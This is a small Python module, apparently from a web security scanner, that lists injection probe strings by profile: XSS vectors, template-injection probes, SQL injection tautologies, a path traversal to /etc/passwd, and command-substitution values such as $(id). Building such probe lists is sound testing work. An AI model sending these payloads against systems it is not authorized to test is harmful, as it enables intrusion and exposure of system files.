from __future__ import annotations


PAYLOADS = {
    "xss": [
        "<script>alert(1)</script>",
        "\"><svg/onload=alert(1)>",
        "'><img src=x onerror=alert(1)>",
        "{{7*7}}",
    ],
    "sqli": [
        "'",
        "\"",
        "' OR '1'='1",
        "\" OR \"1\"=\"1",
        "1' ORDER BY 1--",
    ],
    "errors": [
        "../../../../etc/passwd",
        "%00",
        "`id`",
        "$(id)",
        "${{7*7}}",
    ],
}

PAYLOADS["basic"] = PAYLOADS["xss"] + PAYLOADS["sqli"] + PAYLOADS["errors"]


def get_payloads(profile: str) -> list[str]:
    try:
        return PAYLOADS[profile]
    except KeyError as exc:
        known = ", ".join(sorted(PAYLOADS))
        raise ValueError(f"Unknown profile {profile!r}. Known profiles: {known}") from exc
